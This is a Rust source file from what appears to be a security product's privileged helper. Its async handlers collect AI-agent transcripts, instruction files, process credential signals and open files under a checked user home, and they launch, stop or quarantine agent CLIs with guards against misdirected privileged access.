/// (`harness_launch::measure_print_modes`): `arg1` is a JSON list of
/// `harness_launch::PrintModeQuery`, the reply the answers, per query
/// whether a print-mode marker is on its command line and whether its
/// standard input and output are its terminal, each a yes, a no or
/// unmeasured. No command line, path or device leaves this process. Thin
/// delegate; the standalone core reads through the same function in
/// process. One read at a time (`harness_launch::read_launches_in_slot`): an
/// order that arrives while an earlier read holds the slot (the core stopped
/// waiting for it) answers no process, every harness unmeasured, instead of
/// leaving one more blocked thread per order; a read past the slot's
/// deadline gives it up.
pub async fn utility_harness_print_mode(queries_json: &str) -> Result<String> {
    let queries: Vec<crate::harness_launch::PrintModeQuery> = serde_json::from_str(queries_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse print-mode queries: {}", e))?;
    // The slot is taken here and the process-table read runs through
    // `run_blocking`, holding it until the read ends: one read at a time, off
    // the async workers, and a read that panics answers with `join_error`'s
    // text, never the panic's message (it can quote a path under the user's
    // home). The slot is released on unwind.
    let answers = match crate::harness_launch::take_launch_read_slot() {
        Some(slot) => {
            run_blocking("harness_print_mode", move || {
                crate::harness_launch::measure_print_modes_in_slot(slot, &queries)
            })
            .await?
        }
        None => Vec::new(),
    };
    serde_json::to_string(&answers)
        .map_err(|e| anyhow::anyhow!("Failed to serialize print-mode answers: {}", e))
}

/// BS-10 credential signals for the queried processes
/// (`process_credential_signals::collect_process_credential_signals`): the
/// helper runs the kernel open sensor and can read other processes'
/// environments. Thin delegate; the standalone core calls the same function
/// in-process.
pub async fn utility_process_credential_signals(queries_json: &str) -> Result<String> {
    let queries: Vec<crate::process_credential_signals::ProcessQuery> =
        serde_json::from_str(queries_json)
            .map_err(|e| anyhow::anyhow!("Failed to parse credential signal queries: {}", e))?;
    // Process table reads: off the async workers.
    let batch = tokio::task::spawn_blocking(move || {
        crate::process_credential_signals::collect_process_credential_signals(&queries)
    })
    .await
    .map_err(|e| join_error("Credential signal", e))?;
    serde_json::to_string(&batch)
        .map_err(|e| anyhow::anyhow!("Failed to serialize credential signals: {}", e))
}

/// The open files of the queried processes, read now, and the holders of
/// the lock files around `lock_material_json` (paths; empty for none)
/// (`process_open_files::collect_process_open_files`). Thin delegate; the
/// standalone core calls the same function in-process.
pub async fn utility_process_open_files(
    pids_json: &str,
    lock_material_json: &str,
) -> Result<String> {
    let pids: Vec<u32> = serde_json::from_str(pids_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse open-file pids: {}", e))?;
    let lock_material: Vec<String> = if lock_material_json.trim().is_empty() {
        Vec::new()
    } else {
        serde_json::from_str(lock_material_json)
            .map_err(|e| anyhow::anyhow!("Failed to parse lock material paths: {}", e))?
    };
    // Per-process handle enumeration: off the async workers.
    let batch = tokio::task::spawn_blocking(move || {
        crate::process_open_files::collect_process_open_files(&pids, &lock_material)
    })
    .await
    .map_err(|e| join_error("Open-file", e))?;
    serde_json::to_string(&batch)
        .map_err(|e| anyhow::anyhow!("Failed to serialize open files: {}", e))
}

/// Dev-tree attestation (`dev_tree_attestation::attest_dev_trees`): which
/// toolchain markers and git index facts hold for each path. `reply` selects
/// the reply shape as for [`utility_scan_secret_content`]. Thin delegate; the
/// standalone core calls the same function in-process.
pub async fn utility_attest_dev_trees(paths_json: &str, reply: &str) -> Result<String> {
    let paths: Vec<String> = serde_json::from_str(paths_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse dev-tree attestation paths: {}", e))?;
    // File system walks up to the attestation budget: off the async workers.
    let batch =
        tokio::task::spawn_blocking(move || crate::dev_tree_attestation::attest_dev_trees(&paths))
            .await
            .map_err(|e| join_error("Dev-tree attestation", e))?;
    if reply == crate::helper_tx::BUDGETED_REPLY_ARG {
        serde_json::to_string(&batch)
    } else {
        serde_json::to_string(&batch.attestations)
    }
    .map_err(|e| anyhow::anyhow!("Failed to serialize dev-tree attestations: {}", e))
}

/// Validate the caller-supplied home directory for an agent-surface utility
/// order, and return the home the order works in.
///
/// The core side is the single authority on which home these orders operate
/// against: it resolves `real_home_dir()` once and fails there when it is
/// unavailable, so the standalone arm and the helper arm refuse identically.
/// The helper deliberately does NOT fall back to its own `real_home_dir()` --
/// it runs as root/SYSTEM, so that fallback silently retargets the whole agent
/// surface at the privileged account's home and returns a well-formed, empty
/// result instead of an error.
///
/// The home must be an account's, by the decision `account_session` takes for
/// the programs the helper starts
/// ([`crate::account_session::account_home`]): on macOS and Linux the home
/// the user database records for a login account (not root, a system account
/// or `nobody`) that owns the directory, on Windows a user account's profile
/// directory (`ProfileList`). The order works in the home the record names.
/// On macOS `/Users/x` and `/System/Volumes/Data/Users/x` are one directory
/// (a firmlink): both are accepted, and the order gets `/Users/x` as the
/// record names it.
fn require_caller_home(home: &str, order: &str) -> Result<std::path::PathBuf> {
    if home.trim().is_empty() {
        return Err(anyhow::anyhow!(
            "{}: caller supplied no home directory (the helper never resolves its own -- it runs privileged)",
            order
        ));
    }
    let decided =
        crate::account_session::account_home(std::path::Path::new(home)).map_err(|refusal| {
            anyhow::anyhow!(
                "{}: not a user account's home directory: {}",
                order,
                refusal
            )
        })?;
    restore_edamame_dir_owner_for(&decided, order);
    Ok(decided)
}

/// A `~/.edamame` that a root process created with this user's HOME (a
/// `sudo` run that kept HOME) belongs to root, and the user's own EDAMAME
/// cannot write there (its secret store cannot be created). The helper is
/// root and gives the folder back (`user_home_fs`), after the account
/// decision and in the home it returned (`account_session`: the home the user
/// database records for the login account that owns the given directory),
/// never in the caller's path: a path another account controls could name
/// one home for the check and another for the change. A refused decision
/// changes nothing; the order itself goes on as before.
fn restore_edamame_dir_owner_for(home: &std::path::Path, order: &str) {
    #[cfg(any(target_os = "macos", target_os = "linux"))]
    {
        let decided = match crate::account_session::unix_launch(Some(home)) {
            Ok(launch) => launch.home,
            Err(refusal) => {
                tracing::debug!(
                    "{}: {} owner not checked: {}",
                    order,
                    crate::user_home_fs::EDAMAME_HOME_DIR,
                    refusal
                );
                None
            }
        };
        let Some(decided) = decided else {
            return;
        };
        let folder = decided.join(crate::user_home_fs::EDAMAME_HOME_DIR);
        match crate::user_home_fs::restore_edamame_dir_owner(&decided) {
            Ok(true) => tracing::info!(
                "{}: gave the root-owned {} back to the home's owner",
                order,
                folder.display()
            ),
            Ok(false) => {}
            Err(e) => tracing::debug!(
                "{}: could not check the owner of {}: {}",
                order,
                folder.display(),
                e
            ),
        }
    }
    // Windows: what the helper creates in a profile inherits the profile's
    // ACL, so there is nothing to give back (`user_home_fs`).
    #[cfg(not(any(target_os = "macos", target_os = "linux")))]
    let _ = (home, order);
}

/// Helper-side transcript collection. `arg1` is the agent type, `arg2` is a
/// JSON object with `home` (required, helper-resolved real home of the user)
/// and `options` (CollectOptions JSON, optional). The helper crosses the
/// macOS sandbox boundary on behalf of the (sandboxed) app to read transcript
/// files under the user's actual home directory.
pub async fn utility_collect_agent_transcripts(
    agent_type: &str,
    args_json: &str,
) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        home: String,
        options: crate::agent_transcripts::CollectOptions,
    }

    let args: Args = serde_json::from_str(args_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse collect_agent_transcripts args: {}", e))?;
    let (agent, home) = (agent_type.to_string(), args.home.clone());
    // Transcript file reads under the user's home, on the blocking pool. Past
    // its limit the order is answered with an error, for this agent alone.
    crate::agent_transcripts::time_limit::within(
        agent_type,
        &args.home,
        crate::agent_transcripts::time_limit::HELPER_COLLECTION_LIMIT,
        move || {
            let home_path = require_caller_home(&home, "collect_agent_transcripts")?;
            crate::agent_transcripts::collect_to_json(&agent, &home_path, &args.options)
        },
    )
    .await
}

/// The folders one agent used, from its records under the user's home, for an
/// application that may not read them. `arg1` is the agent type, `arg2` a
/// JSON object with `home` (required, the user's real home). Answers with an
/// `agent_folders::AgentFolderReading`. The first readings after a start may
/// each stop before the end of the records (`complete` is false): the next
/// order goes on from there.
pub async fn utility_collect_agent_folders(agent_type: &str, args_json: &str) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        home: String,
    }

    let args: Args = serde_json::from_str(args_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse collect_agent_folders args: {}", e))?;
    let (agent, home) = (agent_type.to_string(), args.home.clone());
    crate::agent_transcripts::time_limit::within(
        // Apart from the collection of the same agent's transcripts.
        &format!("{agent_type}/folders"),
        &args.home,
        crate::agent_transcripts::time_limit::HELPER_COLLECTION_LIMIT,
        move || {
            let home_path = require_caller_home(&home, "collect_agent_folders")?;
            let reading = crate::agent_folders::read_agent_folders(&agent, &home_path)?;
            serde_json::to_string(&reading)
                .map_err(|e| anyhow::anyhow!("Failed to serialize the folders of an agent: {}", e))
        },
    )
    .await
}

/// Which of the given agent types have a detected headless CLI on this host.
/// `arg1` is a JSON array of agent types; `arg2` is a JSON object with `home`
/// (the user's real home, so user-level install locations are probed even
/// though the helper runs as root). Returns a JSON array of agent types.
#[cfg(any(target_os = "macos", target_os = "linux", target_os = "windows"))]
pub async fn utility_detect_agent_clis(agent_types_json: &str, args_json: &str) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        home: String,
    }

    let agent_types: Vec<String> = serde_json::from_str(agent_types_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse detect_agent_clis agent types: {}", e))?;
    let args: Args = serde_json::from_str(args_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse detect_agent_clis args: {}", e))?;
    // A file probe per agent, search directory and binary name.
    run_blocking("detect_agent_clis", move || {
        let home_path = require_caller_home(&args.home, "detect_agent_clis")?;
        let detected = crate::agent_cli_insight::detect_agent_clis(&agent_types, Some(&home_path));
        serde_json::to_string(&detected)
            .map_err(|e| anyhow::anyhow!("Failed to serialize detected agent CLIs: {}", e))
    })
    .await?
}

/// Run a read-only, ephemeral Enlightenment Coach insight generation through
/// a detected agent CLI. `arg1` is the agent type; `arg2` is a JSON object
/// `{"prompt": "...", "home": "..."}`. Returns the extracted model text (the
/// core-side envelope validator decides whether it is acceptable). The CLI
/// runs as the account that owns `home`, as for the interactive run below.
#[cfg(any(target_os = "macos", target_os = "linux", target_os = "windows"))]
pub async fn utility_run_agent_cli_insight(agent_type: &str, args_json: &str) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        prompt: String,
        home: String,
    }

    let args: Args = serde_json::from_str(args_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse run_agent_cli_insight args: {}", e))?;
    // The account decision first, then the CLI's file probes from the home
    // it returned (as `detect_agent_clis`), on the blocking pool; the CLI
    // itself runs as an async child process.
    let home = args.home;
    let resolve_type = agent_type.to_string();
    let prepared = run_blocking("run_agent_cli_insight", move || {
        let home_path = require_caller_home(&home, "run_agent_cli_insight")?;
        crate::agent_cli_insight::prepare_agent_cli(
            &resolve_type,
            Some(&home_path),
            crate::account_session::StartKind::Background,
        )
    })
    .await??;

    crate::agent_cli_insight::run_prepared_agent_cli_insight(agent_type, prepared, &args.prompt)
        .await
}

/// Launch an **interactive** fix run in a real terminal window through a
/// detected agent CLI. This opens a user-visible terminal in the target user's
/// desktop session, seeds the prompt, and lets the agent's native approval UI
/// gate every tool call -- so the operator reads and confirms each step. The
/// terminal and the CLI run as the account that owns `home`
/// (`account_session`): on Windows the helper (SYSTEM) starts them with the
/// logon token of a session that account has open, in that session, and
/// refuses when it has none; on macOS/Linux the root helper switches to the
/// account. A home of root, of a system account or of no account is refused.
///
/// `arg1` is the agent type; `arg2` is a JSON object
/// `{"workspace_path": "...", "prompt": "...", "home": "..."}`. Returns the
/// JSON-serialized `AgentCliFixSpawn` confirmation (interactive launches are
/// watched live in the operator's terminal, so there is no captured log file).
#[cfg(any(target_os = "macos", target_os = "linux", target_os = "windows"))]
pub async fn utility_run_agent_cli_fix_interactive(
    agent_type: &str,
    args_json: &str,
) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        workspace_path: String,
        prompt: String,
        home: String,
    }

    let args: Args = serde_json::from_str(args_json).map_err(|e| {
        anyhow::anyhow!("Failed to parse run_agent_cli_fix_interactive args: {}", e)
    })?;
    let agent_type = agent_type.to_string();
    // File writes and a terminal process spawn in the user's session.
    run_blocking("run_agent_cli_fix_interactive", move || {
        let home_path = require_caller_home(&args.home, "run_agent_cli_fix_interactive")?;
        let spawn = crate::agent_cli_insight::run_agent_cli_fix_interactive(
            &agent_type,
            &args.workspace_path,
            &args.prompt,
            Some(&home_path),
        )?;
        serde_json::to_string(&spawn).map_err(|e| {
            anyhow::anyhow!(
                "Failed to serialize interactive fix launch confirmation: {}",
                e
            )
        })
    })
    .await?
}

/// Build the structural agent-visibility bundle (MCP inventory + risk findings,
/// agent component inventories, capability-graph edges) for the host. Like
/// `utility_collect_agent_transcripts`, this crosses the macOS sandbox boundary
/// on behalf of the (sandboxed) app so MCP config files under the user's actual
/// home directory are readable.
///
/// `arg1` is a reserved domain selector (`"all"` for MVP -- the full bundle is
/// always built in one discovery pass since it is cheap). `arg2` is a JSON
/// object carrying the user home: `{"home": "/Users/foo"}` (empty -> resolve
/// `real_home_dir()`).
/// B4: the kernel-side sensors running in this helper, for the core's
/// coverage record. No arguments; a stateless query.
pub async fn utility_collect_sensor_coverage(_arg1: &str, _arg2: &str) -> Result<String> {
    let snapshot = crate::sensor_coverage::collect_sensor_coverage();
    serde_json::to_string(&snapshot)
        .map_err(|e| anyhow::anyhow!("Failed to serialize sensor coverage: {}", e))
}

/// The kernel process events this helper's sensors delivered at or after
/// `arg1` (epoch milliseconds; empty or 0 for the whole ring), for the app's
/// lineage table (`process_event_relay::process_events_since`), with the
/// events of the processes still running that the ring evicted since (the
/// live record: a core that restarted while the helper ran on reads the
/// creations the ring no longer holds), the helper's launch-read slot
/// counters, and the listing of the pids in `arg2` (a JSON array; empty for
/// none). Thin delegate; the standalone core drains the ring in process.
pub async fn utility_process_events_since(since_ms: &str, listed_pids: &str) -> Result<String> {
    let since_ms = match since_ms.trim() {
        "" => 0,
        text => text
            .parse::<u64>()
            .map_err(|e| anyhow::anyhow!("Invalid since timestamp: {}", e))?,
    };
    let listed_pids: Vec<u32> = match listed_pids.trim() {
        "" => Vec::new(),
        text => {
            serde_json::from_str(text).map_err(|e| anyhow::anyhow!("Invalid pid list: {}", e))?
        }
    };
    // A process table read for the listed pids, a copy of up to the whole
    // ring, and its serialization.
    run_blocking("process_events_since", move || {
        let batch = crate::process_event_relay::process_events_since(since_ms, &listed_pids);
        serde_json::to_string(&batch)
            .map_err(|e| anyhow::anyhow!("Failed to serialize process events: {}", e))
    })
    .await?
}

/// Who is on the other end of one of the core's RPC connections
/// (`rpc_peer::resolve_rpc_peer`): the holders of the client end, the
/// kernel's record of it, each process's live chain, the sensor's mark.
/// `arg1` is an `rpc_peer::RpcPeerRequest` as JSON. Every resolution
/// answered is logged where only the privileged account reads it
/// (`rpc_peer::log_resolution`).
pub async fn utility_resolve_rpc_peer(request: &str) -> Result<String> {
    let request: crate::rpc_peer::RpcPeerRequest = serde_json::from_str(request)
        .map_err(|e| anyhow::anyhow!("Invalid RPC peer request: {}", e))?;
    let resolution = run_blocking("resolve_rpc_peer", {
        let request = request.clone();
        move || crate::rpc_peer::resolve_rpc_peer(&request)
    })
    .await?;
    crate::rpc_peer::log_resolution(&request, &resolution).await;
    serde_json::to_string(&resolution)
        .map_err(|e| anyhow::anyhow!("Failed to serialize the RPC peer resolution: {}", e))
}

/// The processes recorded per file of the agent transcript stores, and the
/// shell calls read as transcripts grew, that changed since the cursor in
/// `arg1` (a `store_writer_relay::StoreWritersCursor` as JSON; empty for
/// everything). Thin delegate (`store_writer_relay::store_writers_since`);
/// the standalone core calls the same function in process.
pub async fn utility_store_writers_since(cursor_json: &str) -> Result<String> {
    let cursor = match cursor_json.trim() {
        "" => crate::store_writer_relay::StoreWritersCursor::default(),
        text => serde_json::from_str(text)
            .map_err(|e| anyhow::anyhow!("Invalid store-writers cursor: {}", e))?,
    };
    // The record's table is a synchronous lock its reader retries for, and
    // the read drains the events the sensors queued.
    run_blocking("store_writers_since", move || {
        let batch = crate::store_writer_relay::store_writers_since(&cursor);
        serde_json::to_string(&batch)
            .map_err(|e| anyhow::anyhow!("Failed to serialize store writers: {}", e))
    })
    .await?
}

/// Platform signature verdicts for the binaries in `arg1` (a JSON array of
/// paths): the helper runs the verification outside the app's sandbox
/// (`publisher_attestation::attest_binaries`). Thin delegate; the standalone
/// core calls the same function in process.
pub async fn utility_attest_binaries(paths_json: &str) -> Result<String> {
    let paths: Vec<String> = serde_json::from_str(paths_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse binary paths: {}", e))?;
    // A platform-tool spawn per cold path: off the async workers.
    let batch =
        tokio::task::spawn_blocking(move || crate::publisher_attestation::attest_binaries(&paths))
            .await
            .map_err(|e| join_error("Binary attestation", e))?;
    serde_json::to_string(&batch)
        .map_err(|e| anyhow::anyhow!("Failed to serialize binary attestations: {}", e))
}

pub async fn utility_collect_agent_visibility(_domain: &str, args_json: &str) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        home: String,
    }

    let args: Args = serde_json::from_str(args_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse collect_agent_visibility args: {}", e))?;
    // Configuration file reads and walks under the user's home.
    let home = args.home.clone();
    run_reading("collect_agent_visibility", &home, move || {
        let home_path = require_caller_home(&args.home, "collect_agent_visibility")?;
        let bundle = crate::agent_visibility::build_visibility_bundle(&home_path);
        serde_json::to_string(&bundle)
            .map_err(|e| anyhow::anyhow!("Failed to serialize visibility bundle: {}", e))
    })
    .await
}

/// Read a single instruction artifact body (skill / command / rule) on demand,
/// honoring the privacy tier (invariant I5). Crosses the macOS sandbox boundary
/// on behalf of the sandboxed app so files under the user's real home
/// (`~/.cursor/skills/...`, `~/.claude/...`) are readable.
///
/// `arg1` is the privacy tier selector (`metadata_only` | `redacted_excerpt` |
/// `forensic_full_content`). `arg2` is a JSON object `{"path": "...",
/// "home": "..."}`. The shared foundation reader enforces both guards
/// (instruction-artifact shape + confinement under `home`), so an arbitrary
/// file cannot be exfiltrated through this order.
pub async fn utility_read_instruction_content(tier: &str, args_json: &str) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        path: String,
        home: String,
    }

    let args: Args = serde_json::from_str(args_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse read_instruction_content args: {}", e))?;

    if args.path.trim().is_empty() {
        return Err(anyhow::anyhow!("read_instruction_content: empty path"));
    }

    let tier = tier.to_string();
    // A file read under the user's home.
    let path = args.path.clone();
    run_reading("read_instruction_content", &path, move || {
        let home_path = require_caller_home(&args.home, "read_instruction_content")?;
        let result = crate::agent_visibility::read_instruction_content(
            std::path::Path::new(&args.path),
            &home_path,
            &tier,
        );
        serde_json::to_string(&result)
            .map_err(|e| anyhow::anyhow!("Failed to serialize instruction content result: {}", e))
    })
    .await
}

/// The hosts the instruction files of a session's project name. `arg1` is
/// `{"project": "...", "home": "...", "session_started_at": "..."}`; returns a
/// `project_instructions::ProjectInstructionHosts` as JSON. The guards (inside
/// the home, inside the project, unchanged since the session started) live in
/// the shared function; no text of a file is returned.
pub async fn utility_project_instruction_hosts(arg1: &str) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        project: String,
        home: String,
        session_started_at: chrono::DateTime<chrono::Utc>,
    }

    let args: Args = serde_json::from_str(arg1)
        .map_err(|e| anyhow::anyhow!("Failed to parse project_instruction_hosts args: {}", e))?;
    // A walk of the project's instruction directories.
    let project = args.project.clone();
    run_reading("project_instruction_hosts", &project, move || {
        let home_path = require_caller_home(&args.home, "project_instruction_hosts")?;
        let found = crate::project_instructions::project_instruction_hosts(
            std::path::Path::new(&args.project),
            &home_path,
            args.session_started_at,
        );
        serde_json::to_string(&found)
            .map_err(|e| anyhow::anyhow!("Failed to serialize project instruction hosts: {}", e))
    })
    .await
}

/// The user of an account quits the application: an update that is installed
/// afterwards does not open it ([`crate::app_return`]). `home` is the
/// account's home, required (`require_caller_home`: it says whose application
/// it is). Helpers before 2.4.3 do not know this order, and open nothing.
#[cfg(target_os = "macos")]
pub async fn utility_note_user_quit(home: &str) -> Result<String> {
    let home = home.to_string();
    let home = run_blocking("note_user_quit", move || {
        require_caller_home(&home, "note_user_quit")
    })
    .await??;
    crate::app_return::note_user_quit(&home)
        .await
        .map_err(|e| anyhow::anyhow!("note_user_quit: {}", e))?;
    Ok("".to_string())
}

/// Operator hard kill (L2 thin delegate). `arg1` is `{"pid": u32,
/// "expected_path": String}`; the verdict is
/// `process_control::KillProcessOutcome` as JSON. No caller home is needed:
/// the target is identified by pid + image path, and the guards
/// (protected images, a required and matching image path) live in the
/// shared primitive.
pub async fn utility_kill_process(arg1: &str) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        pid: u32,
        expected_path: String,
    }
    let args: Args = serde_json::from_str(arg1)
        .map_err(|e| anyhow::anyhow!("kill_process: invalid arguments: {}", e))?;
    // Process table reads, and up to two seconds of waiting for the exit.
    let outcome = run_blocking("kill_process", move || {
        crate::process_control::kill_process(args.pid, &args.expected_path)
    })
    .await?;
    serde_json::to_string(&outcome)
        .map_err(|e| anyhow::anyhow!("Failed to serialize kill_process outcome: {}", e))
}

/// Stop, or probe, the running processes of AI agents named by slug (L2
/// thin delegate). `arg1` is a `process_control::AgentStopRequest` as JSON;
/// the answer is its `AgentStopReport` as JSON. The request names agents
/// only: what an agent's processes are is read here, from the published stop
/// plans, and the guards (this product's programs, system and session
/// processes, a pid handed out again) live in the shared function. No caller
/// home is needed: nothing under a home is read.
pub async fn utility_agent_stop(arg1: &str) -> Result<String> {
    let request: crate::process_control::AgentStopRequest = serde_json::from_str(arg1)
        .map_err(|e| anyhow::anyhow!("agent_stop: invalid arguments: {}", e))?;
    // Process table reads, the grace period, and the wait for a forced stop.
    let report = run_blocking(crate::process_control::AGENT_STOP_ORDER, move || {
        crate::process_control::stop_agent_processes(&request)
    })
    .await?;
    serde_json::to_string(&report)
        .map_err(|e| anyhow::anyhow!("Failed to serialize agent_stop report: {}", e))
}

/// Check, lock or release the launch programs of AI agents named by slug
/// (L2 thin delegate). `arg1` is a `process_control::AgentQuarantineRequest`
/// as JSON; the answer is its `AgentQuarantineReport` as JSON. The request
/// names agents only: which files are an agent's launch programs is read
/// here, from the published quarantine plans, and what is never locked is
/// decided in the shared function. The plans name places under the user's
/// home, so the home is needed and must be a user account's
/// (`require_caller_home`), except to release every lock: that reads the
/// ledger and every home.
pub async fn utility_agent_quarantine(arg1: &str) -> Result<String> {
    use crate::process_control::{
        quarantine_agent_programs, AgentQuarantineAction, AgentQuarantineRequest,
        AGENT_QUARANTINE_ORDER,
    };
    let mut request: AgentQuarantineRequest = serde_json::from_str(arg1)
        .map_err(|e| anyhow::anyhow!("agent_quarantine: invalid arguments: {}", e))?;
    // File reads and changes, and the wait for another process that is
    // changing the locks.
    run_blocking(AGENT_QUARANTINE_ORDER, move || {
        if request.action != AgentQuarantineAction::RevertAll {
            request.home = require_caller_home(&request.home, AGENT_QUARANTINE_ORDER)?
                .to_string_lossy()
                .into_owned();
        }
        serde_json::to_string(&quarantine_agent_programs(&request))
            .map_err(|e| anyhow::anyhow!("Failed to serialize agent_quarantine report: {}", e))
    })
    .await?
}

/// Reveal a path in the operator's file manager. Crosses the macOS sandbox
/// boundary so transcript / instruction folders under the real home are
/// openable from the sandboxed app. `path` is absolute or a dash-encoded
/// workspace slug; `user_home` is the target user's home, required
/// (`require_caller_home`: the helper never falls back to its own).
pub async fn utility_reveal_path_in_file_manager(path: &str, user_home: &str) -> Result<String> {
    if path.trim().is_empty() {
        return Err(anyhow::anyhow!("reveal_path_in_file_manager: empty path"));
    }
    let path = path.to_string();
    let user_home = user_home.to_string();
    // Path resolution on disk and a file manager process spawn.
    run_blocking("reveal_path_in_file_manager", move || {
        let home_path = require_caller_home(&user_home, "reveal_path_in_file_manager")?;
        let result = crate::file_reveal::reveal_path_in_file_manager(&path, &home_path);
        serde_json::to_string(&result)
            .map_err(|e| anyhow::anyhow!("Failed to serialize reveal result: {}", e))
    })
    .await?
}

/// Resolve the distinct workspace roots referenced by a set of transcript
/// `source_paths` and collect each root's project-scoped instruction inventory
/// (`.cursor/rules`, `.claude/skills`, top-level `AGENTS.md`, ...). Like
/// `utility_collect_agent_visibility`, this crosses the macOS sandbox boundary
/// on behalf of the (sandboxed) app so the user's actual project directories are
/// readable.
///
/// `arg1` is reserved (unused). `arg2` is a JSON object carrying the transcript
/// source paths: `{"source_paths": ["/Users/.../projects/<slug>/.../x.jsonl"]}`.
/// The helper resolves each slug back to an on-disk directory itself (the app
/// cannot), so only the raw transcript paths cross the boundary.
pub async fn utility_collect_workspace_inventory(
    _reserved: &str,
    args_json: &str,
) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        source_paths: Vec<String>,
    }

    let args: Args = serde_json::from_str(args_json)
        .map_err(|e| anyhow::anyhow!("Failed to parse collect_workspace_inventory args: {}", e))?;

    // Walks of each workspace root's instruction directories.
    run_reading("collect_workspace_inventory", "", move || {
        let inventories =
            crate::agent_visibility::collect_workspace_inventories(&args.source_paths);
        serde_json::to_string(&inventories)
            .map_err(|e| anyhow::anyhow!("Failed to serialize workspace inventories: {}", e))
    })
    .await
}

/// Confirm which observed instruction paths are absent on disk (a `NotFound`
/// stat, symlinks followed). Like `utility_collect_workspace_inventory`, this
/// crosses the macOS sandbox boundary on behalf of the (sandboxed) app so the
/// user's actual project / drive directories are stat-able.
///
/// `arg1` is reserved (unused). `arg2` is a JSON object carrying the candidate
/// paths: `{"paths": ["/Users/.../skills/x/SKILL.md"]}`. Returns a JSON array of
/// the confirmed-absent subset; the caller drops exactly those and keeps
/// everything else (fail-open).
pub async fn utility_confirm_absent_instruction_paths(
    _reserved: &str,
    args_json: &str,
) -> Result<String> {
    #[derive(serde::Deserialize)]
    struct Args {
        paths: Vec<String>,
    }

    let args: Args = serde_json::from_str(args_json).map_err(|e| {
        anyhow::anyhow!(
            "Failed to parse confirm_absent_instruction_paths args: {}",
            e
        )
    })?;

    // A stat per candidate path (a drive or network folder can be slow).
    run_reading("confirm_absent_instruction_paths", "", move || {
        let absent = crate::agent_visibility::confirm_absent_instruction_paths(&args.paths);
        serde_json::to_string(&absent)
            .map_err(|e| anyhow::anyhow!("Failed to serialize absent instruction paths: {}", e))
    })
    .await
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
pub async fn utility_start_file_monitor(paths_json: &str, start_args_json: &str) -> Result<String> {
    // The process sensor this start may start reads the params first,
    // whether or not the capture runs (`file_monitor_start_config`).
    start_file_monitor_with(
        paths_json,
        start_args_json,
        crate::fim_support::file_monitor_start_config,
    )
    .await
}

/// `utility_start_file_monitor` with the watcher's configuration made by
/// `make_config` (on the blocking pool, as the start): the seam a test uses
/// to start a watcher without the process's delivery probe directory.
///
/// The start runs in a task of its own. A caller that goes away (its
/// deadline, a closed connection) drops this order's future, never the
/// lifecycle: the watcher a start made is always stored, and the next start
/// or stop stops it. A watcher dropped without `stop()` keeps its Endpoint
/// Security sink installed (macOS), and every later watcher of the process
/// falls back to FSEvents with no writer on its events.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
async fn start_file_monitor_with(
    paths_json: &str,
    start_args_json: &str,
    make_config: fn() -> flodbadd::fim::FimConfig,
) -> Result<String> {
    let paths_json = paths_json.to_string();
    let start_args_json = start_args_json.to_string();
    tokio::spawn(async move {
        start_file_monitor_detached(&paths_json, &start_args_json, make_config).await
    })
    .await
    .map_err(|e| join_error("start_file_monitor", e))?
}

/// A started watcher not stored in `FIM_WATCHER` yet. Dropped before the
/// store (a panic after the start, the start's task dropped at shutdown), it
/// stops the watcher: a watcher dropped without `stop()` keeps its
/// Endpoint Security sink installed (macOS), its threads and its
/// publications.
#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
struct UnstoredWatcher(Option<FimWatcher>);

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
impl UnstoredWatcher {
    fn new(watcher: FimWatcher) -> Self {
        Self(Some(watcher))
    }

    /// The watcher, for the store: the guard no longer stops it.
    fn into_stored(mut self) -> FimWatcher {
        self.0
            .take()
            .expect("an unstored watcher holds its watcher until the store")
    }
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
impl Drop for UnstoredWatcher {
    fn drop(&mut self) {
        if let Some(watcher) = self.0.take() {
            watcher.stop();
            #[cfg(test)]
            blocking_probe::enter("start_file_monitor.unstored_stopped");
        }
    }
}

#[cfg(all(
    any(target_os = "macos", target_os = "linux", target_os = "windows"),
    feature = "fim"
))]
async fn start_file_monitor_detached(
    paths_json: &str,
    start_args_json: &str,
    make_config: fn() -> flodbadd::fim::FimConfig,
) -> Result<String> {
    #[derive(Default, serde::Deserialize)]
    struct StartFileMonitorArgs {
        user_home: String,
    }

    let start_args = if start_args_json.trim().is_empty() {
        StartFileMonitorArgs::default()
    } else {
        serde_json::from_str::<StartFileMonitorArgs>(start_args_json).unwrap_or_else(|_| {
            StartFileMonitorArgs {
                user_home: start_args_json.to_string(),
            }
        })
    };
    let user_home = start_args.user_home;
    let raw_paths: Vec<String> = serde_json::from_str(paths_json).unwrap_or_default();
    // Where the transcript stores the follower attaches live, or why none.
    let stores_home = (!user_home.is_empty())
        .then(|| std::path::PathBuf::from(&user_home))
        .ok_or_else(|| crate::fim_support::NO_HOME.to_string());

    // In the watchdog's table under a name of its own: the order's entry
    // leaves with its caller, this one when the start ends.
    let _in_flight = crate::helper_watchdog::track_order(
        "start_file_monitor (detached)",
        crate::helper_watchdog::SLOW_UTILITY_ORDER,
    );
